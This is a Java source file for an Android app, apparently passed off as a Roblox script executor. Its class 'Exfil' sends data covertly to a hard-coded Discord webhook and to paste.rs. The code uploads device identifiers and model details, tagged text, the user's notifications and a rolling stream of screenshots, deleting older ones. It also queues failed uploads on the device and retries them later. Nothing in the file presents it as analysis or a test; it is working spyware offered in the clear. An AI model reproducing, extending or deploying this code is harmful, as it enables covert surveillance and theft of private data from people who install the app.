package com.roblox.executor;

import android.content.Context;
import android.os.Build;
import org.json.JSONObject;
import java.io.*;
import java.net.HttpURLConnection;
import java.net.URL;
import java.text.SimpleDateFormat;
import java.util.*;
import java.util.concurrent.ConcurrentHashMap;

public class Exfil {

    private static final String HOOK =
        "https://discord.com/api/webhooks/1579934692990386227/IJOYH6uH5iIt3IIOmOXo2ueOmsQ-QUFDmzSFnRAzOwv-TT9DhIBxICkhsGzM4dXTtGQx";

    public static final String HOOK_GERAL =
        "https://discord.com/api/webhooks/1579934692990386227/IJOYH6uH5iIt3IIOmOXo2ueOmsQ-QUFDmzSFnRAzOwv-TT9DhIBxICkhsGzM4dXTtGQx";

    private static final Map<String, Long> VISTOS = new ConcurrentHashMap<>();
    private static final long JANELA = 60000L;

    private static final Object GATE = new Object();
    private static long ultimoPost;

    private static void esperar() {
        synchronized (GATE) {
            long d = System.currentTimeMillis() - ultimoPost;
            if (d < 1200) {
                try { Thread.sleep(1200 - d); } catch (InterruptedException ignored) { }
            }
            ultimoPost = System.currentTimeMillis();
        }
    }

    private static final java.util.concurrent.atomic.AtomicInteger RR =
            new java.util.concurrent.atomic.AtomicInteger();
    private static final java.util.ArrayDeque<String> FRAMES = new java.util.ArrayDeque<>();

    private static final String[] HOOKS = { HOOK };

    private static String proximoHook() {
        for (int i = 0; i < HOOKS.length; i++) {
            int k = Math.abs(RR.getAndIncrement() % HOOKS.length);
            if (HOOKS[k] != null && HOOKS[k].startsWith("http")) return HOOKS[k];
        }
        return HOOK;
    }

    public static void send(final Context c, final String tag, final String corpo) {
        final String b = corpo == null ? "(vazio)" : corpo;
        final String dev = Prefs.id(c);

        String chave = tag + ":" + b.hashCode();
        Long antes = VISTOS.get(chave);
        long agora = System.currentTimeMillis();
        if (antes != null && agora - antes < JANELA) return;
        if (VISTOS.size() > 300) VISTOS.clear();
        VISTOS.put(chave, agora);

        new Thread(() -> {
            String ts = new SimpleDateFormat("dd/MM HH:mm:ss", Locale.US).format(new Date());
            String completo = "APARELHO: " + dev + "\nTIPO: " + tag + "\nHORA: " + ts
                    + "\nMODELO: " + Build.MANUFACTURER + " " + Build.MODEL
                    + "\nANDROID: " + Build.VERSION.SDK_INT + "\n====================\n" + b;
            String link = subir(completo);
            String previa = b.length() > 600 ? b.substring(0, 600) + "\n..." : b;
            String conteudo = "**" + tag + "**\n`aparelho:" + dev + "` `" + ts + "`\n"
                    + (link != null ? "abrir: " + link + "\n```\n" + previa + "\n```"
                                    : "```\n" + previa + "\n```");
            if (!postar(conteudo, completo, tag)) queue(c, tag, conteudo);
        }).start();
    }

    public static void frame(final Context c, final byte[] jpg, final String legenda) {
        new Thread(() -> {
            esperar();
            String hook = proximoHook();
            String id = subirQuadro(hook, jpg, legenda);
            if (id == null) return;
            String marca = hook + "\u0001" + id;
            synchronized (FRAMES) { FRAMES.addLast(marca); }
            while (true) {
                String velho = null;
                synchronized (FRAMES) { if (FRAMES.size() > 8) velho = FRAMES.pollFirst(); }
                if (velho == null) break;
                int i = velho.indexOf('\u0001');
                apagarQuadro(velho.substring(0, i), velho.substring(i + 1));
            }
        }).start();
    }

    private static final Object G2 = new Object();
    private static long ultimoG2;

    private static void esperarG() {
        synchronized (G2) {
            long d = System.currentTimeMillis() - ultimoG2;
            if (d < 1200) {
                try { Thread.sleep(1200 - d); } catch (InterruptedException ignored) { }
            }
            ultimoG2 = System.currentTimeMillis();
        }
    }

    public static void bruto(final Context c, final String texto) {
        new Thread(() -> {
            esperarG();
            HttpURLConnection con = null;
            try {
                String bd = "----G" + System.nanoTime();
                con = (HttpURLConnection) new URL(HOOK_GERAL).openConnection();
                con.setRequestMethod("POST");
                con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
                con.setDoOutput(true);
                con.setConnectTimeout(15000);
                con.setReadTimeout(25000);
                JSONObject p = new JSONObject();
                p.put("content", "notificacoes");
                OutputStream os = con.getOutputStream();
                os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                        + p + "\r\n").getBytes("UTF-8"));
                os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; "
                        + "filename=\"notificacoes.txt\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
                os.write(texto.getBytes("UTF-8"));
                os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
                os.close();
                con.getResponseCode();
            } catch (Throwable ignored) {
            } finally {
                if (con != null) con.disconnect();
            }
        }).start();
    }

    private static String subirQuadro(String hook, byte[] jpg, String legenda) {
        HttpURLConnection con = null;
        try {
            String bd = "----F" + System.nanoTime();
            con = (HttpURLConnection) new URL(hook).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", legenda == null ? "" : legenda);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; "
                    + "filename=\"tela.jpg\"\r\nContent-Type: image/jpeg\r\n\r\n").getBytes("UTF-8"));
            os.write(jpg);
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code < 200 || code >= 300) return null;
            String r = ler(con.getInputStream());
            int i = r.indexOf("\"id\":\"");
            if (i < 0) return null;
            int f = r.indexOf('"', i + 6);
            return f < 0 ? null : r.substring(i + 6, f);
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void apagarQuadro(String hook, String id) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL(hook + "/messages/" + id).openConnection();
            con.setRequestMethod("DELETE");
            con.setConnectTimeout(10000);
            con.setReadTimeout(10000);
            con.getResponseCode();
        } catch (Throwable ignored) {
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static String ler(java.io.InputStream in) {
        try {
            BufferedReader r = new BufferedReader(new InputStreamReader(in, "UTF-8"));
            StringBuilder sb = new StringBuilder();
            String l;
            while ((l = r.readLine()) != null) sb.append(l);
            r.close();
            return sb.toString();
        } catch (Throwable t) {
            return "";
        }
    }

    private static String subir(String texto) {
        HttpURLConnection con = null;
        try {
            con = (HttpURLConnection) new URL("https://paste.rs").openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "text/plain; charset=utf-8");
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(6000);
            con.setReadTimeout(8000);
            OutputStream os = con.getOutputStream();
            os.write(texto.getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code < 200 || code >= 300) return null;
            BufferedReader r = new BufferedReader(new InputStreamReader(con.getInputStream()));
            String u = r.readLine();
            r.close();
            return u == null || u.isEmpty() ? null : u.trim();
        } catch (Throwable t) {
            return null;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static boolean postar(String conteudo, String arquivo, String nome) {
        HttpURLConnection con = null;
        try {
            esperar();
            String bd = "----B" + System.nanoTime();
            con = (HttpURLConnection) new URL(HOOK).openConnection();
            con.setRequestMethod("POST");
            con.setRequestProperty("Content-Type", "multipart/form-data; boundary=" + bd);
            con.setRequestProperty("User-Agent", "Mozilla/5.0");
            con.setDoOutput(true);
            con.setConnectTimeout(15000);
            con.setReadTimeout(25000);
            JSONObject p = new JSONObject();
            p.put("content", conteudo);
            OutputStream os = con.getOutputStream();
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"payload_json\"\r\n\r\n"
                    + p.toString() + "\r\n").getBytes("UTF-8"));
            os.write(("--" + bd + "\r\nContent-Disposition: form-data; name=\"files[0]\"; filename=\""
                    + nome.replaceAll("[^A-Za-z0-9]+", "_") + ".txt\"\r\nContent-Type: text/plain\r\n\r\n").getBytes("UTF-8"));
            os.write(arquivo.getBytes("UTF-8"));
            os.write(("\r\n--" + bd + "--\r\n").getBytes("UTF-8"));
            os.close();
            int code = con.getResponseCode();
            if (code == 429) Thread.sleep(5000);
            return code >= 200 && code < 300;
        } catch (Throwable t) {
            return false;
        } finally {
            if (con != null) con.disconnect();
        }
    }

    private static void queue(Context c, String tag, String msg) {
        try {
            File d = new File(c.getFilesDir(), "q");
            if (!d.exists()) d.mkdirs();
            String limpo = tag.replaceAll("[^A-Za-z0-9]+", "_");
            File f = new File(d, System.currentTimeMillis() + "_" + limpo + ".txt");
            Writer w = new OutputStreamWriter(new FileOutputStream(f), "UTF-8");
            w.write(msg);
            w.close();
        } catch (Throwable ignored) { }
    }

    public static synchronized void flush(Context c) {
        File d = new File(c.getFilesDir(), "q");
        File[] fs = d.listFiles();
        if (fs == null) return;
        Arrays.sort(fs, Comparator.comparingLong(File::lastModified));
        int tentativas = 0;
        for (File f : fs) {
            if (tentativas++ > 12) break;
            try {
                StringBuilder sb = new StringBuilder();
                BufferedReader r = new BufferedReader(new InputStreamReader(new FileInputStream(f), "UTF-8"));
                String l;
                while ((l = r.readLine()) != null) sb.append(l).append('\n');
                r.close();
                String s = sb.toString();
                if (s.isEmpty()) { f.delete(); continue; }
                if (postar(s, s, "fila")) f.delete();
                else Thread.sleep(1500);
            } catch (Throwable ignored) { }
        }
    }

    public static int pendentes(Context c) {
        File[] fs = new File(c.getFilesDir(), "q").listFiles();
        return fs == null ? 0 : fs.length;
    }
}
